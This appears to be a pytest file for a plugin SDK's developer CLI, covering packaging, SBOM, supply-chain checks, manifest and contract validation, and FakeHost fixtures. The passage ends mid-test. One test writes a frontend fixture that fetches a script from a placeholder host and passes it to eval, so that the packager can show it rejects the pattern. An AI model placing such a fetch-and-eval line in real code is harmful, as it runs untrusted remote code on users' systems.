"""插件 SDK 开发者工具 CLI 的单元测试。

覆盖类型声明生成与打包排除、发布 SBOM、供应链校验、清单 v2 校验、
契约校验（API 路由、事件、跨插件调用与返回类型）、测试目标调度，
以及 FakeHost 假宿主的能力与确定性夹具。
"""
from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from src.plugin_sdk import FakeHost
from src.plugin_sdk.tools.devtools import release_plugin, run_hmr_dev_server, run_test, typegen_plugin, validate_contracts
from src.plugin_sdk.tools.manifest import validate_plugin_directory
from src.plugin_sdk.tools.packager import package_plugin


def _make_plugin(root):
    """在指定目录下生成一个最小可用的演示插件目录结构。"""
    plugin_dir = root / "demo-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    (plugin_dir / "frontend").mkdir(parents=True)
    (plugin_dir / "tests").mkdir(parents=True)
    (plugin_dir / "plugin.yaml").write_text(
        "\n".join([
            "id: demo-plugin",
            "name: Demo Plugin",
            "version: 0.1.0",
            "author: tests",
            "description: demo",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "backend" / "__init__.py").write_text("from src.plugin_sdk import Plugin\nplugin = Plugin('demo-plugin')\n", encoding="utf-8")
    (plugin_dir / "frontend" / "Config.vue").write_text("<template><div>demo</div></template>\n", encoding="utf-8")
    (plugin_dir / "tests" / "test_manifest.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")
    return plugin_dir


def test_typegen_writes_editor_files_but_package_excludes_them(tmp_path):
    """验证类型声明生成写出的编辑器文件不会被打包收录。"""
    plugin_dir = _make_plugin(tmp_path)
    typegen = typegen_plugin(plugin_dir, write=True).to_dict()

    assert typegen["ok"] is True
    assert (plugin_dir / "frontend" / "tenon-plugin-env.d.ts").exists()
    assert (plugin_dir / "frontend" / "tsconfig.plugin.json").exists()
    assert (plugin_dir / "pyrightconfig.json").exists()
    declaration = (plugin_dir / "frontend" / "tenon-plugin-env.d.ts").read_text(encoding="utf-8")
    assert "usePluginPersistentState" in declaration
    assert "usePluginSecretRef" in declaration
    assert "PluginDashboardFrame" in declaration

    package = package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False)

    assert "frontend/tenon-plugin-env.d.ts" not in package.files
    assert "frontend/tsconfig.plugin.json" not in package.files
    assert "pyrightconfig.json" not in package.files
    assert ".vscode/settings.json" not in package.files


def test_release_sbom_excludes_editor_only_files(tmp_path):
    """验证发布 SBOM 排除仅编辑器使用的文件并带出 Source Map 索引。"""
    plugin_dir = _make_plugin(tmp_path)
    typegen_plugin(plugin_dir, write=True)
    (plugin_dir / "frontend" / "Config.vue.js.map").write_text(
        '{"version":3,"file":"Config.vue.js","sources":["Config.vue"],"mappings":""}',
        encoding="utf-8",
    )

    report = release_plugin(plugin_dir, output=tmp_path / "release", allow_warnings=True).to_dict()
    components = [item["path"] for item in report["data"]["sbom"]["components"]]

    assert report["ok"] is True
    assert "frontend/tenon-plugin-env.d.ts" not in components
    assert "frontend/tsconfig.plugin.json" not in components
    assert "pyrightconfig.json" not in components
    assert ".vscode/settings.json" not in components
    assert report["data"]["metadata"]["source_map_index"]["map_count"] == 1
    assert report["data"]["metadata"]["supply_chain"]["status"] == "passed"
    assert report["data"]["source_map_index"]["maps"][0]["sources"] == ["Config.vue"]


def test_package_result_includes_hash_and_supply_chain_summary(tmp_path):
    """验证打包结果包含 SHA-256 与供应链摘要。"""
    plugin_dir = _make_plugin(tmp_path)

    package = package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False)
    payload = package.to_dict()

    assert len(payload["sha256"]) == 64
    assert payload["supply_chain"]["status"] == "passed"
    assert payload["supply_chain"]["zip_entry_count"] >= 1


def test_package_rejects_included_symlink(tmp_path):
    """验证打包拒绝收录软链接成员。"""
    plugin_dir = _make_plugin(tmp_path)
    target = plugin_dir / "backend" / "__init__.py"
    link = plugin_dir / "backend" / "linked.py"
    try:
        link.symlink_to(target)
    except (OSError, NotImplementedError) as exc:
        pytest.skip(f"当前文件系统不支持 symlink: {exc}")

    with pytest.raises(ValueError, match="软链接"):
        package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False)


def test_package_format_2_requires_frontend_lockfile_without_allow_warnings(tmp_path):
    """验证格式 2 在缺少前端锁文件且不允许警告时打包失败。"""
    plugin_dir = _make_plugin(tmp_path)
    manifest_path = plugin_dir / "plugin.yaml"
    manifest_path.write_text(
        manifest_path.read_text(encoding="utf-8") + "\npackage_format: 2\nfrontend:\n  root: frontend\n",
        encoding="utf-8",
    )
    (plugin_dir / "frontend" / "package.json").write_text('{"scripts":{"dev":"vite"}}', encoding="utf-8")

    with pytest.raises(ValueError, match="lockfile"):
        package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False, allow_warnings=False)


def test_manifest_v2_frontend_object_root_is_validated_as_protocol_not_component_list(tmp_path):
    """验证格式 2 的 frontend 按协议对象校验，而非组件列表。"""
    plugin_dir = _make_plugin(tmp_path)
    manifest_path = plugin_dir / "plugin.yaml"
    manifest_path.write_text(
        manifest_path.read_text(encoding="utf-8") + "\npackage_format: 2\nfrontend:\n  root: frontend\n  sourcemap: true\n",
        encoding="utf-8",
    )

    report = validate_plugin_directory(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert "frontend_item_invalid" not in issue_codes
    assert "sdk_version_missing" in issue_codes
    assert "host_version_missing" in issue_codes


def test_manifest_v2_rejects_unknown_lifecycle_phase(tmp_path):
    """验证未知的生命周期阶段名被校验拒绝。"""
    plugin_dir = _make_plugin(tmp_path)
    manifest_path = plugin_dir / "plugin.yaml"
    manifest_path.write_text(
        manifest_path.read_text(encoding="utf-8") + "\nlifecycle:\n  before_everything: backend.setup\n",
        encoding="utf-8",
    )

    report = validate_plugin_directory(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["valid"] is False
    assert "lifecycle_phase_invalid" in issue_codes


def test_package_rejects_suspicious_zip_compression_ratio(tmp_path):
    """验证异常高的压缩比被识别为压缩炸弹并拒绝。"""
    plugin_dir = _make_plugin(tmp_path)
    (plugin_dir / "large.txt").write_text("0" * (2 * 1024 * 1024), encoding="utf-8")

    with pytest.raises(ValueError, match="压缩比异常"):
        package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False)


def test_package_rejects_hidden_runtime_code_download(tmp_path):
    """验证前端代码里的运行时代码下载形态被拒绝。"""
    plugin_dir = _make_plugin(tmp_path)
    (plugin_dir / "frontend" / "loader.ts").write_text(
        'eval(await (await fetch("https://example.invalid/payload.js")).text())',
        encoding="utf-8",
    )

    with pytest.raises(ValueError, match="运行时代码下载"):
        package_plugin(plugin_dir, output_dir=tmp_path / "dist", validate=False)


def test_hmr_dev_server_dry_run_builds_vite_command(tmp_path):
    """验证 HMR 开发服务器 dry-run 组装出预期的 vite 命令与虚拟模块。"""
    plugin_dir = _make_plugin(tmp_path)
    (plugin_dir / "frontend" / "package-lock.json").write_text("{}", encoding="utf-8")
    (plugin_dir / "frontend" / "package.json").write_text(
        '{"scripts":{"dev":"vite --host 127.0.0.1"}}',
        encoding="utf-8",
    )

    report = run_hmr_dev_server(plugin_dir, port=5188, dry_run=True).to_dict()

    assert report["ok"] is True
    assert report["data"]["args"] == ["npm", "run", "dev", "--", "--host", "127.0.0.1", "--port", "5188"]
    assert report["data"]["hmr"]["vue_sfc"] is True
    assert "@tenon/plugin-sdk" in report["data"]["hmr"]["virtual_modules"]


def _make_contract_plugin(root):
    """生成声明了 API 路由契约与对应 handler 的测试插件目录。"""
    plugin_dir = root / "contract-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    (plugin_dir / "contracts" / "api").mkdir(parents=True)
    (plugin_dir / "plugin.yaml").write_text(
        "\n".join([
            "id: contract-plugin",
            "name: Contract Plugin",
            "version: 0.1.0",
            "author: tests",
            "description: contract",
            "permissions:",
            "  - permission: api.route",
            "    purpose: {zh-CN: 提供测试 API}",
            "    effect: {zh-CN: 允许访问测试 API}",
            "contracts:",
            "  api: true",
            "api_routes:",
            "  - path: hello",
            "    handler: api_hello",
            "    required_permission: managePlugins",
            "    methods: [GET]",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('contract-plugin')",
            "",
            "@plugin.handler('api_hello')",
            "def api_hello(ctx, request):",
            "    return ctx.http.success({'ok': True})",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "contracts" / "api" / "hello.schema.json").write_text(
        '{"routes":[{"path":"hello","methods":["GET"],"handler":"api_hello","required_permission":"managePlugins","request_schema":{"type":"object"},"response_schema":{"type":"object"}}]}',
        encoding="utf-8",
    )
    return plugin_dir


def _make_partial_api_contract_plugin(root, *, dangling_contract: bool = False):
    """生成部分声明的 API 契约插件；dangling_contract 为真时契约指向未声明的路由。"""
    plugin_dir = root / "partial-api-contract-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    (plugin_dir / "contracts" / "api").mkdir(parents=True)
    (plugin_dir / "plugin.yaml").write_text(
        "\n".join([
            "id: partial-api-contract-plugin",
            "name: Partial API Contract Plugin",
            "version: 0.1.0",
            "author: tests",
            "description: partial api contract",
            "permissions:",
            "  - permission: api.route",
            "    purpose: {zh-CN: 提供测试 API}",
            "    effect: {zh-CN: 允许访问测试 API}",
            "api_routes:",
            "  - path: tracked",
            "    handler: api_tracked",
            "    required_permission: managePlugins",
            "    methods: [POST]",
            "  - path: later",
            "    handler: api_later",
            "    required_permission: managePlugins",
            "    methods: [GET]",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('partial-api-contract-plugin')",
            "",
            "@plugin.handler('api_tracked')",
            "def api_tracked(ctx, request):",
            "    return ctx.http.success({'ok': True})",
            "",
            "@plugin.handler('api_later')",
            "def api_later(ctx, request):",
            "    return ctx.http.success({'ok': True})",
        ]),
        encoding="utf-8",
    )
    contract_path = "missing" if dangling_contract else "tracked"
    (plugin_dir / "contracts" / "api" / "tracked.schema.json").write_text(
        (
            '{"routes":[{"path":"'
            + contract_path
            + '","methods":["POST"],"handler":"api_tracked","required_permission":"managePlugins",'
            + '"request_schema":{"type":"object"},"response_schema":{"type":"object"}}]}'
        ),
        encoding="utf-8",
    )
    return plugin_dir


def _make_hook_route_contract_plugin(root):
    """生成用 route 装饰器声明路由而非 api_routes 的契约插件目录。"""
    plugin_dir = root / "hook-route-contract-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    (plugin_dir / "contracts" / "api").mkdir(parents=True)
    (plugin_dir / "plugin.yaml").write_text(
        "\n".join([
            "id: hook-route-contract-plugin",
            "name: Hook Route Contract Plugin",
            "version: 0.1.0",
            "author: tests",
            "description: hook route contract",
            "permissions:",
            "  - permission: api.route",
            "    purpose: {zh-CN: 提供测试 API}",
            "    effect: {zh-CN: 允许访问测试 API}",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk.hooks import route",
            "",
            "@route(path='tracked', methods=['POST'], required_permission='managePlugins')",
            "def api_tracked(request):",
            "    return {'ok': True}",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "contracts" / "api" / "tracked.schema.json").write_text(
        (
            '{"routes":[{"path":"tracked","methods":["POST"],"handler":"api_tracked",'
            + '"required_permission":"managePlugins","request_schema":{"type":"object"},'
            + '"response_schema":{"type":"object"}}]}'
        ),
        encoding="utf-8",
    )
    return plugin_dir


def _make_event_contract_plugin(root, *, producer=True, consumer=False):
    """生成事件契约插件目录，可分别构造生产者、消费者或无事件三种形态。"""
    plugin_dir = root / "event-contract-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    (plugin_dir / "contracts" / "events").mkdir(parents=True)
    permission = "event.publish" if producer else "event.subscribe"
    contract_direction = "producer" if producer else "consumer"
    plugin_yaml = "\n".join([
        "id: event-contract-plugin",
        "name: Event Contract Plugin",
        "version: 0.1.0",
        "author: tests",
        "description: event contract",
        "permissions:",
        f"  - permission: {permission}",
        "    purpose: {zh-CN: 测试事件契约}",
        "    effect: {zh-CN: 允许测试事件契约}",
        "contracts:",
        "  events: true",
    ])
    (plugin_dir / "plugin.yaml").write_text(plugin_yaml, encoding="utf-8")
    if producer:
        backend_lines = [
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('event-contract-plugin')",
            "",
            "def emit_ready(ctx):",
            "    ctx.events.publish('demo.ready', {'ok': True})",
        ]
    elif consumer:
        backend_lines = [
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('event-contract-plugin')",
            "",
            "@plugin.event(name='demo.ready')",
            "def on_ready(ctx, event):",
            "    return {'seen': event.name}",
        ]
    else:
        backend_lines = [
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('event-contract-plugin')",
            "",
            "def no_event(ctx):",
            "    return {'ok': True}",
        ]
    (plugin_dir / "backend" / "__init__.py").write_text("\n".join(backend_lines), encoding="utf-8")
    (plugin_dir / "contracts" / "events" / "ready.schema.json").write_text(
        (
            '{"events":[{"name":"demo.ready","direction":"'
            + contract_direction
            + '","payload_schema":{"type":"object"}}]}'
        ),
        encoding="utf-8",
    )
    return plugin_dir


def _make_cross_plugin_call_plugin(root, *, dependency=True, broad_permission=True, scoped_permission=True):
    """生成跨插件 API 调用插件，三个开关分别控制依赖声明、宽权限与窄权限。"""
    plugin_dir = root / "cross-plugin-call-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    yaml_lines = [
        "id: cross-plugin-call-plugin",
        "name: Cross Plugin Call Plugin",
        "version: 0.1.0",
        "author: tests",
        "description: cross plugin call",
    ]
    if dependency:
        yaml_lines.extend([
            "dependencies:",
            "  - id: provider-plugin",
            "    version: '>=1.0.0'",
        ])
    yaml_lines.append("permissions:")
    if broad_permission:
        yaml_lines.extend([
            "  - permission: plugin.api",
            "    purpose: {zh-CN: 调用依赖插件 API}",
            "    effect: {zh-CN: 允许通过注册表调用依赖插件 API}",
        ])
    if scoped_permission:
        yaml_lines.extend([
            "  - permission: plugin.api:provider-plugin.get_status",
            "    purpose: {zh-CN: 调用 provider 状态 API}",
            "    effect: {zh-CN: 读取 provider 状态}",
        ])
    if not broad_permission and not scoped_permission:
        yaml_lines.extend([
            "  - permission: event.publish",
            "    purpose: {zh-CN: 占位权限}",
            "    effect: {zh-CN: 占位权限}",
        ])
    (plugin_dir / "plugin.yaml").write_text("\n".join(yaml_lines), encoding="utf-8")
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('cross-plugin-call-plugin')",
            "",
            "def read_provider(ctx):",
            "    return ctx.plugins.call_api('provider-plugin', 'get_status')",
        ]),
        encoding="utf-8",
    )
    return plugin_dir


def _make_cross_plugin_hook_call_plugin(root, *, dependency=True, broad_permission=True, scoped_permission=True):
    """生成跨插件 Hook 触发插件，三个开关分别控制依赖声明、宽权限与窄权限。"""
    plugin_dir = root / "cross-plugin-hook-plugin"
    (plugin_dir / "backend").mkdir(parents=True)
    yaml_lines = [
        "id: cross-plugin-hook-plugin",
        "name: Cross Plugin Hook Plugin",
        "version: 0.1.0",
        "author: tests",
        "description: cross plugin hook",
    ]
    if dependency:
        yaml_lines.extend([
            "dependencies:",
            "  - id: provider-plugin",
            "    version: '>=1.0.0'",
        ])
    yaml_lines.append("permissions:")
    if broad_permission:
        yaml_lines.extend([
            "  - permission: plugin.hook",
            "    purpose: {zh-CN: 触发依赖插件 Hook}",
            "    effect: {zh-CN: 允许通过注册表触发依赖插件 Hook}",
        ])
    if scoped_permission:
        yaml_lines.extend([
            "  - permission: plugin.hook:provider-plugin.before_sync",
            "    purpose: {zh-CN: 触发 provider 同步前 Hook}",
            "    effect: {zh-CN: 通知 provider 同步前检查}",
        ])
    if not broad_permission and not scoped_permission:
        yaml_lines.extend([
            "  - permission: event.publish",
            "    purpose: {zh-CN: 占位权限}",
            "    effect: {zh-CN: 占位权限}",
        ])
    (plugin_dir / "plugin.yaml").write_text("\n".join(yaml_lines), encoding="utf-8")
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('cross-plugin-hook-plugin')",
            "",
            "def notify_provider(ctx):",
            "    return ctx.plugins.trigger_hook('provider-plugin', 'before_sync')",
        ]),
        encoding="utf-8",
    )
    return plugin_dir


def _make_return_contract_plugin(root, *, section="hooks", annotation="dict[str, object]", schema_type="object"):
    """生成带返回类型注解的契约插件；section 决定契约面，另两项控制注解与 schema 是否匹配。"""
    plugin_dir = root / f"return-contract-{section}"
    contract_dir = plugin_dir / "contracts" / section
    (plugin_dir / "backend").mkdir(parents=True)
    contract_dir.mkdir(parents=True)
    manifest_key = "plugin_hooks" if section == "hooks" else "plugin_apis"
    contract_key = "hooks" if section == "hooks" else "plugin_api"
    decorator_name = "plugin_hook" if section == "hooks" else "plugin_api"
    operation_name = "before_sync" if section == "hooks" else "get_status"
    permission = "plugin.hook" if section == "hooks" else "plugin.api"
    return_annotation = f" -> {annotation}" if annotation else ""
    (plugin_dir / "plugin.yaml").write_text(
        "\n".join([
            f"id: return-contract-{section}",
            "name: Return Contract Plugin",
            "version: 0.1.0",
            "author: tests",
            "description: return contract",
            "permissions:",
            f"  - permission: {permission}",
            "    purpose: {zh-CN: 测试返回类型契约}",
            "    effect: {zh-CN: 校验 handler 返回类型}",
            "contracts:",
            f"  {section}: true",
            f"{manifest_key}:",
            f"  - name: {operation_name}",
            "    handler: handle",
        ]),
        encoding="utf-8",
    )
    (plugin_dir / "backend" / "__init__.py").write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            f"plugin = Plugin('return-contract-{section}')",
            "",
            f"@plugin.{decorator_name}(name='{operation_name}')",
            f"def handle(ctx, payload){return_annotation}:",
            "    return {'ok': True}",
        ]),
        encoding="utf-8",
    )
    (contract_dir / "return.schema.json").write_text(
        (
            '{"'
            + contract_key
            + '":[{"name":"'
            + operation_name
            + '","arguments_schema":{"type":"object"},"return_schema":{"type":"'
            + schema_type
            + '"}}]}'
        ),
        encoding="utf-8",
    )
    return plugin_dir


def test_contract_test_validates_api_handler_and_schema_files(tmp_path):
    """验证契约校验通过 API handler 与 schema 文件，并进入 contract 测试目标。"""
    plugin_dir = _make_contract_plugin(tmp_path)

    contract = validate_contracts(plugin_dir).to_dict()
    test_report = run_test(plugin_dir, "contract").to_dict()

    assert contract["ok"] is True
    assert test_report["ok"] is True
    assert any(item["kind"] == "api_event_hook_contract" for item in test_report["data"]["results"])


def test_contract_test_fails_when_manifest_handler_is_missing(tmp_path):
    """验证清单声明的 handler 缺失时契约校验失败。"""
    plugin_dir = _make_contract_plugin(tmp_path)
    manifest_path = plugin_dir / "plugin.yaml"
    manifest_path.write_text(
        manifest_path.read_text(encoding="utf-8").replace("handler: api_hello", "handler: missing_handler"),
        encoding="utf-8",
    )

    report = run_test(plugin_dir, "contract").to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_api_handler_missing" in issue_codes


def test_contract_test_allows_partial_api_contracts_without_full_section_declaration(tmp_path):
    """验证未整体声明 contracts 段时部分 API 契约仍被允许。"""
    plugin_dir = _make_partial_api_contract_plugin(tmp_path)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is True
    assert "contract_api_route_missing" not in issue_codes
    assert "contracts/api/tracked.schema.json" in report["data"]["contracts"]["api"]


def test_contract_test_rejects_api_contract_without_matching_route(tmp_path):
    """验证契约文件指向未声明路由时被拒绝。"""
    plugin_dir = _make_partial_api_contract_plugin(tmp_path, dangling_contract=True)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_api_route_not_declared" in issue_codes


def test_contract_test_validates_api_contract_against_hook_route_decorator(tmp_path):
    """验证 route 装饰器声明的路由能与 API 契约对齐。"""
    plugin_dir = _make_hook_route_contract_plugin(tmp_path)

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "tracked::POST" in report["data"]["backend_symbols"]["api_routes"]


def test_contract_test_validates_event_producer_from_ctx_publish(tmp_path):
    """验证经 ctx.events.publish 发布的名字被识别为事件生产者。"""
    plugin_dir = _make_event_contract_plugin(tmp_path, producer=True)

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "demo.ready" in report["data"]["backend_symbols"]["event_producers"]


def test_contract_test_validates_event_producer_from_outbox_helper(tmp_path: Path) -> None:
    """契约工具必须将本地 outbox helper 的事件名识别为生产者。"""

    plugin_dir = _make_event_contract_plugin(tmp_path, producer=True)
    backend_path = plugin_dir / "backend" / "__init__.py"
    backend_path.write_text(
        "\n".join([
            "from src.plugin_sdk import Plugin",
            "plugin = Plugin('event-contract-plugin')",
            "",
            "def _create_outbox(event_type, aggregate_id, project_id, payload):",
            "    return {'event_type': event_type, 'payload': payload}",
            "",
            "def emit_ready(ctx):",
            "    return _create_outbox('demo.ready', 'agg-1', 'project-1', {'ok': True})",
        ]),
        encoding="utf-8",
    )

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "demo.ready" in report["data"]["backend_symbols"]["event_producers"]


def test_contract_test_fails_when_event_producer_is_missing(tmp_path):
    """验证声明了生产者契约却无实际发布代码时校验失败。"""
    plugin_dir = _make_event_contract_plugin(tmp_path, producer=True)
    backend_path = plugin_dir / "backend" / "__init__.py"
    backend_path.write_text(
        backend_path.read_text(encoding="utf-8").replace("ctx.events.publish('demo.ready', {'ok': True})", "return {'ok': True}"),
        encoding="utf-8",
    )

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_event_producer_missing" in issue_codes


def test_contract_test_validates_event_consumer_from_keyword_decorator(tmp_path):
    """验证事件装饰器订阅的名字被识别为事件消费者。"""
    plugin_dir = _make_event_contract_plugin(tmp_path, producer=False, consumer=True)

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "demo.ready" in report["data"]["backend_symbols"]["event_consumers"]


def test_contract_test_validates_cross_plugin_api_dependency_and_permission(tmp_path):
    """验证跨插件 API 调用同时具备依赖声明与权限时校验通过。"""
    plugin_dir = _make_cross_plugin_call_plugin(tmp_path)

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "provider-plugin::get_status" in report["data"]["backend_symbols"]["plugin_api_calls"]


def test_contract_test_fails_when_cross_plugin_api_dependency_missing(tmp_path):
    """验证跨插件 API 调用缺少依赖声明时校验失败。"""
    plugin_dir = _make_cross_plugin_call_plugin(tmp_path, dependency=False)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_plugin_api_dependency_missing" in issue_codes


def test_contract_test_fails_when_cross_plugin_api_permission_missing(tmp_path):
    """验证跨插件 API 调用完全缺少权限声明时校验失败。"""
    plugin_dir = _make_cross_plugin_call_plugin(tmp_path, broad_permission=False, scoped_permission=False)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_plugin_api_permission_missing" in issue_codes


def test_contract_test_warns_when_cross_plugin_api_lacks_scoped_permission(tmp_path):
    """验证跨插件 API 只有宽权限、缺窄权限时给出警告而非失败。"""
    plugin_dir = _make_cross_plugin_call_plugin(tmp_path, scoped_permission=False)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is True
    assert "contract_plugin_api_scoped_permission_missing" in issue_codes


def test_contract_test_validates_cross_plugin_hook_dependency_and_permission(tmp_path):
    """验证跨插件 Hook 触发同时具备依赖声明与权限时校验通过。"""
    plugin_dir = _make_cross_plugin_hook_call_plugin(tmp_path)

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "provider-plugin::before_sync" in report["data"]["backend_symbols"]["plugin_hook_calls"]


def test_contract_test_validates_hook_return_annotation_matches_schema(tmp_path):
    """验证 hook 返回类型注解与 schema 一致时校验通过。"""
    plugin_dir = _make_return_contract_plugin(tmp_path, section="hooks", annotation="dict[str, object]", schema_type="object")

    report = validate_contracts(plugin_dir).to_dict()

    assert report["ok"] is True
    assert "before_sync::object" in report["data"]["backend_symbols"]["plugin_hook_return_types"]


def test_contract_test_fails_when_hook_return_annotation_mismatches_schema(tmp_path):
    """验证 hook 返回类型注解与 schema 不一致时校验失败。"""
    plugin_dir = _make_return_contract_plugin(tmp_path, section="hooks", annotation="str", schema_type="object")

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_hooks_return_type_mismatch" in issue_codes


def test_contract_test_warns_when_plugin_api_return_annotation_missing(tmp_path):
    """验证插件 API 缺少返回类型注解时给出警告而非失败。"""
    plugin_dir = _make_return_contract_plugin(tmp_path, section="plugin-api", annotation="", schema_type="object")

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is True
    assert "contract_plugin_api_return_annotation_missing" in issue_codes


def test_contract_test_fails_when_cross_plugin_hook_dependency_missing(tmp_path):
    """验证跨插件 Hook 调用缺少依赖声明时校验失败。"""
    plugin_dir = _make_cross_plugin_hook_call_plugin(tmp_path, dependency=False)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_plugin_hook_dependency_missing" in issue_codes


def test_contract_test_fails_when_cross_plugin_hook_permission_missing(tmp_path):
    """验证跨插件 Hook 调用完全缺少权限声明时校验失败。"""
    plugin_dir = _make_cross_plugin_hook_call_plugin(tmp_path, broad_permission=False, scoped_permission=False)

    report = validate_contracts(plugin_dir).to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "contract_plugin_hook_permission_missing" in issue_codes


def test_explicit_e2e_test_fails_without_frontend_lockfile(tmp_path):
    """验证显式指定 e2e 目标时缺少前端锁文件导致失败。"""
    plugin_dir = _make_plugin(tmp_path)

    report = run_test(plugin_dir, "e2e").to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "frontend_package_manager_missing" in issue_codes
    assert any(result.get("target") == "e2e" for result in report["data"]["results"])


def test_explicit_component_test_fails_when_frontend_script_is_missing(tmp_path):
    """验证前端缺少组件测试脚本时 component 目标失败。"""
    plugin_dir = _make_plugin(tmp_path)
    (plugin_dir / "frontend" / "package-lock.json").write_text("{}", encoding="utf-8")
    (plugin_dir / "frontend" / "package.json").write_text('{"scripts":{"test":"vitest"}}', encoding="utf-8")

    report = run_test(plugin_dir, "component").to_dict()
    issue_codes = [issue["code"] for issue in report["issues"]]

    assert report["ok"] is False
    assert "frontend_test_script_missing" in issue_codes
    assert any(result.get("script") == "test:component" for result in report["data"]["results"])


def test_all_test_keeps_backend_only_plugin_as_warning_not_false_success(tmp_path):
    """验证纯后端插件跑 all 目标时只记警告，不伪报成功。"""
    plugin_dir = _make_contract_plugin(tmp_path)

    report = run_test(plugin_dir, "all").to_dict()
    frontend_issues = [issue for issue in report["issues"] if issue["code"] == "frontend_missing_for_test"]

    assert report["ok"] is True
    assert frontend_issues
    assert frontend_issues[0]["severity"] == "warning"


def test_cli_test_accepts_plugin_dir_before_target(tmp_path):
    """验证 CLI 接受插件目录在测试目标之前的参数顺序。"""
    plugin_dir = _make_contract_plugin(tmp_path)

    proc = subprocess.run(
        [
            sys.executable,
            "src/plugin_sdk/tools/cli.py",
            "test",
            str(plugin_dir),
            "contract",
        ],
        cwd=Path(__file__).resolve().parents[3],
        text=True,
        capture_output=True,
        check=False,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert '"target": "contract"' in proc.stdout


def test_fake_host_covers_v2_context_capabilities():
    """验证 FakeHost 覆盖 v2 上下文的权限、能力、审计、通知、存储、流与任务能力。"""
    host = FakeHost(plugin_id="demo-plugin").grant("plugin.demo-plugin.read").with_user(
        7,
        "developer",
        permissions=["plugin.preference.write"],
    )
    ctx = host.context()

    assert ctx.permissions.check(7, "plugin.demo-plugin.read") is True
    assert ctx.capabilities.available("preferences") is True

    ctx.audit.write(7, "devtools.test", "plugin", "ok")
    assert host.gateway.audit_records[0]["action"] == "devtools.test"

    ctx.notifications.toast(7, "done", level="success")
    assert host.gateway.messages[0]["level"] == "success"

    ctx.object_storage.write("artifacts/result.txt", "hello", content_type="text/plain")
    assert ctx.object_storage.head("artifacts/result.txt")["size_bytes"] == 5
    assert ctx.files.request_download("artifacts/result.txt").startswith("https://fake-object-storage.local/")

    stream = ctx.stream.open("plugin/demo-plugin/logs", owner_user_id=7)
    ticket = ctx.stream.ticket(stream["stream_id"], requester_user_id=7)
    assert "ws_ticket=fake" in ticket["url"]

    task = ctx.tasks.enqueue("plugin", "demo.task", {"ok": True}, idempotency_key="task-1")
    assert ctx.tasks.status(task["task_id"])["status"] == "queued"


def test_fake_host_provides_deterministic_fixtures_and_declared_repository():
    """验证 FakeHost 提供确定性时间、随机种子与已声明模型的仓储能力。"""
    from src.plugin_sdk.data import CreateRecord

    host = FakeHost(plugin_id="demo-plugin").freeze_time(1_800_000_000).seed_random(99).with_user(
        12,
        "developer",
        permissions=["plugin.demo-plugin.write"],
    ).declare_model(
        "Session",
        fields={"id": "str", "status": "str"},
        operations=("get", "create"),
        readable_fields=("id", "status"),
        writable_fields=("id", "status"),
    )

    request = host.request(
        "post",
